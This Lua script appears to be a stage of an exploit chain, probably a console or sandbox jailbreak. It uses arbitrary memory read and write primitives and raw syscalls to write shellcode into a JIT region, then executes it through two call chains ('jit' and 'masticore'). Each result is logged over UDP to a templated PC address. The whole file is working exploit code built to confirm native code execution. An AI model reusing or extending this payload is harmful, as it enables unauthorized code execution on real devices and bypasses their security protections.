local PC_IP = "${PC_IP}"
local function htons(p) return ((p << 8) | (p >> 8)) & 0xFFFF end
local function parse_ip_le(ip)
    local a,b,c,d = ip:match("(%d+)%.(%d+)%.(%d+)%.(%d+)")
    return (d<<24) | (c<<16) | (b<<8) | a
end
local log_sock = create_socket(AF_INET, SOCK_DGRAM, 0)
local log_addr = malloc(16)
write8(log_addr + 1, 2)
write16(log_addr + 2, htons(${LOG_PORT}))
write32(log_addr + 4, parse_ip_le(PC_IP))
local function logline(s)
    print(s)
    pcall(syscall.sendto, log_sock, s .. "\n", #s + 1, 0, log_addr, 16)
end
local function ev(c, extra)
    logline(string.format('{"probe":"p3","name":"exec","c":%q%s}', c, extra or ""))
end

-- ---------------------------------------------------------- 0. chain sanity
ev("pre_getpid")
local ok, pid = pcall(function()
    local fn = jit_func_wrap(jit_getpid_addr)
    return fn()
end)
ev("post_getpid", string.format(',"ok":%s,"pid":%d', tostring(ok), tonumber(pid) or -1))

-- ------------------------------------------- 1. what lives at the JIT region
for i = 0, 3 do
    ev("jit_text", string.format(',"addr":"0x%X","v":"0x%X"', 0x9009D8000 + i * 8, read64(0x9009D8000 + i * 8)))
end

-- ------------------------------------------------- 2. bare ret at SHELLCODE
write_shellcode(SHELLCODE_BASE, "c3")
ev("ret_bytes", string.format(',"v":"0x%X"', read64(SHELLCODE_BASE)))
ev("pre_call_bare_ret")
local ok2, r2 = pcall(function()
    local fn = jit_func_wrap(SHELLCODE_BASE)
    return fn()
end)
ev("post_call_bare_ret", string.format(',"ok":%s,"ret":"0x%X"', tostring(ok2), tonumber(r2) or 0))

-- ------------------------------------------- 3. mov eax,0x1337 ; ret via jit
write_shellcode(SHELLCODE_BASE, "b837130000c3")
ev("pre_call_magic_jit")
local ok3, r3 = pcall(function()
    local fn = jit_func_wrap(SHELLCODE_BASE)
    return fn()
end)
ev("post_call_magic_jit", string.format(',"ok":%s,"ret":"0x%X"', tostring(ok3), tonumber(r3) or 0))

-- ----------------------------------------- 4. same code via masticore chain
ev("pre_call_magic_mast")
local ok4, r4 = pcall(function()
    local fn = func_wrap(SHELLCODE_BASE)
    return fn()
end)
ev("post_call_magic_mast", string.format(',"ok":%s,"ret":"0x%X"', tostring(ok4), tonumber(r4) or 0))

ev("done")
